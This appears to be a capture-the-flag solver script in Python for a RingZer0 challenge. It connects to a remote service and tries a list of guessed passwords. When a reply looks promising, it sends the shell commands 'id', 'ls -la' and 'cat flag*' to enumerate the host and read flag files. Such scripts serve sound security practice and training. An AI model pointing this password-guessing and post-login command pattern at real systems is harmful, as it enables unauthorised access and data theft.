#!/usr/bin/env python3
import re
import select
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10181

candidates = [
    "rao", "Rao", "RAO", "crisco", "CRISCO", "Crisco",
    "NSEC2015", "nsec2015", "remoteauth", "remote-auth",
    "password", "admin", "root", "management", "RaoManagement",
]

def recv_until_idle(s, seconds=2.0):
    out = b""
    end = time.time() + seconds
    while time.time() < end:
        r, _, _ = select.select([s], [], [], 0.15)
        if not r:
            if out:
                break
            continue
        data = s.recv(4096)
        if not data:
            break
        out += data
    return out

def wait_prompt(s, seconds=5.0):
    out = b""
    end = time.time() + seconds
    while time.time() < end and b"Rao password:>" not in out:
        r, _, _ = select.select([s], [], [], 0.2)
        if not r:
            continue
        data = s.recv(4096)
        if not data:
            break
        out += data
    return out

for c in candidates:
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        banner = wait_prompt(s, 5.0)
        s.sendall(c.encode() + b"\n")
        reply = recv_until_idle(s, 3.0)
        text = (banner + reply).decode("latin1", "replace")
        status = "wrong" if "wrong" in text else "interesting"
        print(f"=== {c!r} {status} ===")
        print(repr(text))
        if re.search(r"FLAG-|flag|Good|Correct|shell|#", text, re.I) or status == "interesting":
            s.sendall(b"id\nls -la\ncat flag*\n")
            print(repr(recv_until_idle(s, 3.0).decode("latin1", "replace")))
